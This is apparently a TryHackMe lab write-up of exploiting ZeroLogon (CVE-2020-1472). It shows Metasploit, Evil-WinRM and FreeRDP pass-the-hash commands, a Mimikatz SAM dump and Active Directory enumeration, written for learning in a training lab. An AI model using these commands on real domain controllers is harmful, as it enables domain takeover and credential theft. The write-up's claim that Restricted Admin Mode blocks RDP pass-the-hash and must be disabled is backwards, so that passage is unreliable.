# TryHackMe – ZeroLogon

**Platform:** TryHackMe
**Category:** Active Directory / Windows Security
**CVE:** CVE-2020-1472
**Tools:** Kali Linux, Metasploit, Evil-WinRM, Mimikatz, FreeRDP

## Intro

ZeroLogon (CVE-2020-1472) is a vulnerability in Microsoft's Netlogon protocol. It lets an attacker reset a Domain Controller's password to blank with no credentials needed. This writeup covers exploiting it, then using the access to look around Active Directory.

## Steps

### 1. Set up the Metasploit module

```bash
msfconsole
search zerologon
use auxiliary/admin/dcerpc/cve_2020_1472_zerologon
show options
```

The module needs the target IP and the DC's NetBIOS name.

![Metasploit module options](cap.webp)

### 2. Log in with the hash

After running the exploit and pulling the NTLM hash, I logged into the DC with Evil-WinRM using pass-the-hash:

```bash
evil-winrm -i <TARGET_IP> -u administrator -H <NTLM_HASH>
```

Checked the desktop and grabbed the flag:

```powershell
ls ..\Desktop
cat ..\Desktop\root.txt
```

Then checked the Domain Admins group:

```powershell
(Get-ADGroup "Domain Admins" -Properties *).Member
```

This showed 3 accounts, including the builtin Administrator.

![Evil-WinRM pass-the-hash and AD enumeration](cap2.webp)

### 3. Dump the SAM with Mimikatz

```powershell
. .\Invoke-Mimikatz.ps1
Invoke-Mimikatz -Command '"token::elevate" "privilege::debug" "lsadump::sam"'
```

![SAM dump via Mimikatz](cap3.webp)

This is where SAM and NTDS.dit are easy to mix up:

- **SAM** – local accounts only (Administrator SID 500, Guest, etc.)
- **NTDS.dit** – the real AD database, with every domain account

The Administrator account I logged in with over WinRM is in NTDS.dit, not the SAM. It's a full Domain Admin account, not a "local admin." There's no such thing as a local admin on a DC.

### 4. RDP in with FreeRDP

```bash
xfreerdp /v:<TARGET_IP> /u:administrator /pth:<NTLM_HASH>
```

Restricted Admin Mode (a Group Policy setting) blocks pass-the-hash logins over RDP by default, so this doesn't work until it's disabled. Once it was, I got a full desktop session and opened the flag in Notepad.

![root.txt opened over FreeRDP](cap4.webp)

## What I learned

- How ZeroLogon abuses the Netlogon protocol
- Exploiting with Metasploit, then pivoting with Evil-WinRM
- Enumerating AD groups with PowerShell
- The real difference between SAM and NTDS.dit
- What Restricted Admin Mode does and how to get around it

## Conclusion

First proper writeup. Good intro to AD attack paths, and cleared up SAM vs. NTDS.dit along the way. More to come.

---

**Author:** Amal Soltani
